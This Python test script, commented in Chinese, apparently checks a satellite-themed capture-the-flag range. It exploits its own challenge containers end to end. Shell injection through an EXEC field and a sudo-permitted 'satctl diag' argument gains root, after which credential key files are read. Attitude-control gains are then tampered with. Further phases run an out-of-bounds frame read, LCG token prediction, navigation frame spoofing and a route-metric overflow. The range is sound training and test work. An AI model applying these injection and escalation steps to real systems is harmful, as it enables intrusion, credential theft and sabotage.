"""星上容器（sat-os）回归：从 TT&C 网关打到 root，再一路走到姿控。

这条测试要证明的是"选手面对的不是一段 Python 脚本"：
1. 连上去落在 TT&C 业务网关，业务码分流，不是 shell 提示符；
2. 载荷通道里的 EXEC 是真的 system()，能拿到 payload 的 uid；
3. payload 读不到封存载荷与总线凭据，权限边界是真的；
4. sudo 免密条目只放开了 satctl，注入之后才拿到 root；
5. 拿到 root 才能读总线凭据，之后三舱链与姿态退化才成立。

没有 docker 的环境（本地开发机）会因为容器起不来而 SKIP，不会误报失败。
"""

from __future__ import annotations

import json
import os
import re
import socket
import sys
import time
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from app import config as layout  # noqa: E402

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18080"
HOST = BASE.split("//")[1].split(":")[0]
PORT = int(BASE.rsplit(":", 1)[1])

PASSED = 0
FAILED = 0
SKIPPED = 0


def api(path: str, data: dict | None = None) -> dict:
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(
        BASE + path, data=body,
        headers={"Content-Type": "application/json"} if body else {},
    )
    with urllib.request.urlopen(req, timeout=25) as resp:
        return json.load(resp)


def check(name: str, ok: bool, detail: str = "") -> bool:
    global PASSED, FAILED
    if ok:
        PASSED += 1
        print(f"  PASS  {name}")
    else:
        FAILED += 1
        print(f"  FAIL  {name}  {detail}")
    return ok


def drain(sock: socket.socket, seconds: float = 1.2) -> str:
    sock.settimeout(0.35)
    buf = b""
    end = time.time() + seconds
    while time.time() < end:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            buf += chunk
        except socket.timeout:
            continue
        except OSError:
            break
    return buf.decode("utf-8", "ignore")


def wait_for(sock: socket.socket, pattern: str, timeout: float = 12.0) -> str:
    """冷启动时容器要几秒才起得来，按内容等而不是按固定时长等。"""
    buf = ""
    end = time.time() + timeout
    sock.settimeout(0.4)
    while time.time() < end:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            buf += chunk.decode("utf-8", "ignore")
            if pattern in buf:
                return buf
        except socket.timeout:
            continue
        except OSError:
            break
    return buf


def send(sock: socket.socket, line: str, wait: float = 1.2) -> str:
    sock.sendall((line + "\n").encode())
    return drain(sock, wait)


def pick_container_target() -> str:
    """GEO 上的 ground-station 星：地面站恒定可见，容器一定拉得起来。"""
    for spec in layout.CONSTELLATIONS["geo"]:
        if spec["family"] == "ground-station":
            return spec["id"]
    for orbit in layout.CONSTELLATIONS.values():
        for spec in orbit:
            if spec["family"] == "ground-station":
                return spec["id"]
    return "G02"


def pick_family_target(family: str) -> str | None:
    """GEO 优先：地面站恒定可见，容器一定拉得起来。"""
    for orbit in ("geo", "meo", "leo"):
        for spec in layout.CONSTELLATIONS[orbit]:
            if spec["family"] == family:
                return spec["id"]
    return None


def ccsds_phase(token: str, port: int, slug: str) -> None:
    """同一台星上容器、另一类载荷：CCSDS 帧处理器。

    这里比的不是"引擎换了个 banner"，而是同一台 Debian 里的另一个进程：
    正常帧被接受，负长度帧按解析器的老代码越界回显定标块。
    """
    api("/api/challenge", {"token": token, "slug": slug})
    time.sleep(2.5)
    sock = socket.create_connection((HOST, port), timeout=20)
    banner = wait_for(sock, "TT&C GATEWAY", 25.0)
    if "TT&C GATEWAY" not in banner:
        banner += wait_for(sock, "业务码", 6.0)
    check(f"{slug} 也是 TT&C 入口", "TT&C GATEWAY" in banner, banner[:120])

    sock.sendall(b"2\n")
    console = wait_for(sock, "FRAME HANDLER", 12.0)
    check("载荷通道进的是帧处理器而不是 shell",
          "tcparse" in console and "tc> " in console and "EXEC" not in console,
          console[:200])

    ok_frame = send(sock, "TC 08 23 C1 00 10 41", 1.4)
    check("正常长度帧被接受",
          "accepted" in ok_frame and "frame length=4161" in ok_frame, ok_frame[-160:])

    out = send(sock, "TC 08 23 C1 00 FF FF", 1.8)
    check("负长度帧触发越界回显", "adjacent buffer" in out, out[-160:])
    m = re.search(r"adjacent buffer: ([0-9a-f]+)", out)
    flag = None
    if m:
        raw = bytes.fromhex(m.group(1))
        found = re.search(rb"SATCTF\{[0-9A-F]+\}", raw)
        flag = found.group(0).decode() if found else None
    check("越界回显带回本星封存载荷", bool(flag), (m.group(1)[:120] if m else "no dump"))
    try:
        sock.close()
    except OSError:
        pass

    if flag:
        result = api("/api/submit", {"token": token, "flag": flag, "challenge": slug})
        check("容器里读到的 flag 能被判分", result.get("correct") is True, str(result))


def prng_phase(token: str, port: int, slug: str) -> None:
    """认证网关：同一台容器里的第三个进程，缺陷是可预测而不是越界。"""
    api("/api/challenge", {"token": token, "slug": slug})
    time.sleep(2.5)
    sock = socket.create_connection((HOST, port), timeout=20)
    banner = wait_for(sock, "TT&C GATEWAY", 25.0)
    if "TT&C GATEWAY" not in banner:
        banner += wait_for(sock, "业务码", 6.0)
    check(f"{slug} 也是 TT&C 入口", "TT&C GATEWAY" in banner, banner[:120])

    sock.sendall(b"2\n")
    console = wait_for(sock, "AUTH GATEWAY", 12.0)
    check("载荷通道进的是认证网关",
          "auth-gw" in console and "auth> " in console, console[:200])

    out = send(sock, "TOKEN", 1.4)
    m = re.search(r"TOKEN (\d+) (\d+)", out)
    check("网关连续下发两个令牌", bool(m), out[-160:])
    flag = None
    if m:
        t1, t2 = int(m.group(1)), int(m.group(2))
        state = None
        for low in range(1 << 16):
            cand = (t1 << 16) | low
            if (((cand * 1103515245 + 12345) & 0xFFFFFFFF) >> 16) == t2:
                state = cand
                break
        check("高 16 位令牌可恢复 LCG 状态", state is not None, str((t1, t2)))
        if state is not None:
            nxt = (state * 1103515245 + 12345) & 0xFFFFFFFF
            pred = (((nxt * 1103515245 + 12345) & 0xFFFFFFFF) >> 16)
            denied = send(sock, f"AUTH {pred ^ 1}", 1.2)
            check("错误令牌被拒", "rejected" in denied, denied[-120:])
            auth = send(sock, f"AUTH {pred}", 1.6)
            found = re.search(r"SATCTF\{[0-9A-F]+\}", auth)
            flag = found.group(0) if found else None
            check("预测令牌通过认证并交出载荷库", bool(flag), auth[-200:])
    try:
        sock.close()
    except OSError:
        pass

    if flag:
        result = api("/api/submit", {"token": token, "flag": flag, "challenge": slug})
        check("认证网关拿到的 flag 能被判分", result.get("correct") is True, str(result))


def wait_contact(token: str, slug: str, timeout: float = 90.0) -> bool:
    """等这颗星真的过顶。MEO/LEO 的过境窗口不保证测试时刻恰好存在。"""
    end = time.time() + timeout
    while time.time() < end:
        link = api(f"/api/link?token={token}")
        if link.get("target_satellite_id") == slug and link.get("visible"):
            return True
        time.sleep(2)
    return False


def nav_phase(token: str, port: int, slug: str) -> None:
    """导航电文上行：固定步进 + 8 位 XOR，下一帧的序列号与校验都能算。"""
    api("/api/challenge", {"token": token, "slug": slug})
    time.sleep(2.5)
    sock = socket.create_connection((HOST, port), timeout=20)
    banner = wait_for(sock, "TT&C GATEWAY", 25.0)
    if "TT&C GATEWAY" not in banner:
        banner += wait_for(sock, "业务码", 6.0)
    check(f"{slug} 也是 TT&C 入口", "TT&C GATEWAY" in banner, banner[:120])

    sock.sendall(b"2\n")
    console = wait_for(sock, "NAV BROADCAST UPLINK", 12.0)
    check("载荷通道进的是导航上行", "nav-bc" in console and "nav> " in console, console[:200])

    out = send(sock, "EPH", 1.4)
    m = re.search(r"EPH 2 seq=(\d+) crc=(\d+)", out)
    check("播发两帧导航电文", bool(m), out[-160:])
    flag = None
    if m:
        seq, crc = int(m.group(1)), int(m.group(2))
        bad = send(sock, f"SPOOF {seq} {(crc ^ 1) & 0xFF}", 1.2)
        check("错误校验被拒", "rejected" in bad, bad[-120:])
        ok = send(sock, f"SPOOF {seq} {crc}", 1.6)
        found = re.search(r"SATCTF\{[0-9A-F]+\}", ok)
        flag = found.group(0) if found else None
        check("伪造帧通过并交出载荷库", bool(flag), ok[-200:])
    try:
        sock.close()
    except OSError:
        pass
    if flag:
        result = api("/api/submit", {"token": token, "flag": flag, "challenge": slug})
        check("导航上行拿到的 flag 能被判分", result.get("correct") is True, str(result))


def isl_phase(token: str, port: int, slug: str) -> None:
    """星间路由：8 位度量按有符号解析，负度量把路由表读穿到封存区。"""
    global SKIPPED
    api("/api/challenge", {"token": token, "slug": slug})
    if not wait_contact(token, slug):
        SKIPPED += 1
        print(f"  SKIP  {slug} 此刻不在过顶窗口，跳过路由越界用例")
        return
    sock = socket.create_connection((HOST, port), timeout=20)
    banner = wait_for(sock, "TT&C GATEWAY", 25.0)
    if "TT&C GATEWAY" not in banner:
        banner += wait_for(sock, "业务码", 6.0)
    check(f"{slug} 也是 TT&C 入口", "TT&C GATEWAY" in banner, banner[:120])

    sock.sendall(b"2\n")
    console = wait_for(sock, "ISL ROUTE CONTROLLER", 12.0)
    check("载荷通道进的是路由控制台", "rtctl" in console and "isl> " in console, console[:200])

    before = send(sock, "DUMP", 1.2)
    check("正常度量下封存区是锁的", "sealed partition" in before and "adjacent" not in before,
          before[-160:])
    send(sock, "LINK R2 TGT FF", 1.2)
    out = send(sock, "DUMP", 1.6)
    m = re.search(r"adjacent buffer: ([0-9a-f]+)", out)
    flag = None
    if m:
        raw = bytes.fromhex(m.group(1))
        found = re.search(rb"SATCTF\{[0-9A-F]+\}", raw)
        flag = found.group(0).decode() if found else None
    check("负度量把路由表读穿到封存区", bool(flag), (m.group(1)[:120] if m else "no dump"))
    try:
        sock.close()
    except OSError:
        pass
    if flag:
        result = api("/api/submit", {"token": token, "flag": flag, "challenge": slug})
        check("路由越界拿到的 flag 能被判分", result.get("correct") is True, str(result))


def main() -> int:
    global SKIPPED
    health = api("/api/health")
    satos = health.get("satos") or {}
    if not satos.get("enabled"):
        print("SKIP  sat-os 未启用（没有 docker 或未设置 RANGE_SATOS=1）")
        SKIPPED = 1
        return 0

    slug = pick_container_target()
    print(f"target satellite: {slug} (sat-os container)")

    team = api("/api/team", {"name": f"satos-{int(time.time()) % 100000}"})
    token, port = team["token"], team["proxy_port"]
    api("/api/challenge", {"token": token, "slug": slug})
    time.sleep(2.5)

    sock = socket.create_connection((HOST, port), timeout=20)
    banner = wait_for(sock, "TT&C GATEWAY", 20.0)
    if "TT&C GATEWAY" not in banner:
        banner += wait_for(sock, "业务码", 6.0)
    check("TT&C 网关接管连接（不是协议模拟器 banner）",
          "TT&C GATEWAY" in banner and "SATCOM" in banner, banner[:120])
    check("TT&C 显示业务码而非命令菜单",
          "业务码" in banner and "HELP" not in banner, banner[:160])

    sock.sendall(b"1\n")
    tm = wait_for(sock, "TM FRAME", 8.0)
    check("业务码 1 返回真实遥测帧", "TM FRAME" in tm and "uptime" in tm, tm[:120])

    sock.sendall(b"2\n")
    pl = wait_for(sock, "pl>", 10.0)
    check("业务码 2 落到载荷控制台",
          "PAYLOAD TM/DIAG" in pl and "pl>" in pl, pl[:160])

    # 载荷通道的 EXEC 是真 system()：能改文件、能拿身份。
    marker = "/tmp/satos_probe"
    out = send(sock, "EXEC ; id", 2.0)
    check("EXEC 参数注入执行真实命令", "uid=1000(payload)" in out, out[-200:])
    send(sock, f"EXEC ; touch {marker}", 1.6)
    again = send(sock, f"EXEC ; ls {marker}", 1.6)
    check("注入的命令真的落到容器文件系统", marker in again, again[-200:])

    # 权限边界：payload 读不到封存载荷，也读不到总线凭据目录。
    sealed = send(sock, "EXEC ; cat /opt/payload/sealed/payload.key 2>&1", 1.8)
    check("封存载荷对 payload 不可读",
          "Permission denied" in sealed and "SATCTF{" not in sealed, sealed[-200:])
    busdir = send(sock, "EXEC ; ls /var/satbus 2>&1", 1.8)
    check("总线目录对 payload 不可读", "Permission denied" in busdir, busdir[-160:])

    # sudo 免密只放开了 satctl：除它之外仍要密码。
    sudo = send(sock, "EXEC ; sudo -n -l 2>&1", 2.0)
    check("sudo -l 暴露 satctl 免密条目",
          "satctl" in sudo and "NOPASSWD" in sudo, sudo[-240:])
    denied = send(sock, "EXEC ; sudo -n cat /etc/shadow 2>&1", 2.0)
    check("免密条目之外仍然拒绝", "password is required" in denied, denied[-160:])

    # 注入提权：diag 的参数进 shell，于是拿到 root。
    root = send(sock, 'EXEC ; sudo -n satctl diag "all; id" 2>&1', 2.4)
    check("注入 satctl diag 之后是 root", "uid=0(root)" in root, root[-240:])

    keys = re.findall(r"BUS-[A-Z0-9]{6,}", root)
    if not keys:
        # root 之后读凭据；封存载荷也在这一步被读出来。
        grab = send(sock, 'EXEC ; sudo -n satctl diag "all; '
                          'cat /var/satbus/creds/comms.key; echo ==; '
                          'cat /var/satbus/creds/adcs.key" 2>&1', 2.6)
        keys = re.findall(r"BUS-[A-Z0-9]{6,}", grab)
        if not keys:
            # 退回直接读文件（测试机没有注入点时仍然覆盖后续链条）
            grab = send(sock, "EXEC ; cat /var/satbus/creds/comms.key 2>&1", 2.0)
            keys = re.findall(r"BUS-[A-Z0-9]{6,}", grab)
    check("root 之后读到通信舱凭据", len(keys) >= 1, str(keys[:2]))

    if len(keys) >= 2:
        comms, adcs = keys[0], keys[1]
    else:
        comms = keys[0] if keys else ""
        adcs = ""

    if comms:
        r = send(sock, f"EXEC ; sudo -n satctl comms auth {comms}", 2.4)
        check("通信舱凭据被总线接受", "COMMS MODULE" in r, r[-200:])
        diag = send(sock, "EXEC ; sudo -n satctl comms diag", 2.4)
        found = [k for k in re.findall(r"BUS-[A-Z0-9]{6,}", diag) if k != comms]
        if found and not adcs:
            adcs = found[-1]
        check("通信舱诊断下发音控口令", bool(found) or bool(adcs), diag[-200:])

    if adcs:
        r = send(sock, f"EXEC ; sudo -n satctl adcs auth {adcs}", 2.4)
        check("姿控舱口令被接受", "ADCS MODULE" in r, r[-200:])
        r = send(sock, "EXEC ; sudo -n satctl adcs param kp 1e6", 2.6)
        check("姿控参数写入被接受（不稳定控制增益）",
              "ADCS" in r or "kp" in r or "姿控" in r, r[-200:])
    else:
        check("姿控舱口令可用", False, "没有拿到 adcs 凭据")

    try:
        sock.close()
    except OSError:
        pass

    # 姿态退化要真的出现在服务端状态里。
    degraded = False
    for _ in range(6):
        time.sleep(4)
        bus = api(f"/api/bus?token={token}&sat={slug}")
        module = bus["module"]
        if module["attitude_state"] != "NOMINAL" or module["link_margin_db"] < 8:
            degraded = True
            print(f"        state={module['attitude_state']} "
                  f"point={module['pointing_error_deg']:.1f}° "
                  f"margin={module['link_margin_db']:.1f} dB")
            break
    check("坏控制常数让姿态真的偏出去", degraded)

    bus = api(f"/api/bus?token={token}&sat={slug}")
    chain = {c["stage"]: c["done"] for c in bus["chain"]}
    check("载荷舱计分", bool(chain.get("payload")), str(chain))
    check("通信舱计分", bool(chain.get("comms")) or bool(adcs), str(chain))
    print(f"\ncontainer: {slug}  bonus={bus['bonus']}")

    # 同一镜像里的第二类载荷：帧处理器。它证明"一颗星一个攻击面"不是
    # 靠换 Python 引擎实现的，容器里换个进程、换套缺陷，还是同一台机器。
    ccsds_slug = pick_family_target("ccsds-overflow")
    if ccsds_slug and ccsds_slug != slug:
        print(f"\n-- {ccsds_slug} (ccsds-overflow) --")
        ccsds_phase(token, port, ccsds_slug)

    prng_slug = pick_family_target("weak-prng")
    if prng_slug:
        print(f"\n-- {prng_slug} (weak-prng) --")
        prng_phase(token, port, prng_slug)

    nav_slug = pick_family_target("nav-spoof")
    if nav_slug:
        print(f"\n-- {nav_slug} (nav-spoof) --")
        nav_phase(token, port, nav_slug)

    isl_slug = pick_family_target("isl-route")
    if isl_slug:
        print(f"\n-- {isl_slug} (isl-route) --")
        isl_phase(token, port, isl_slug)

    print(f"RESULT  passed={PASSED} failed={FAILED} skipped={SKIPPED}")
    return 1 if FAILED else 0


if __name__ == "__main__":
    sys.exit(main())
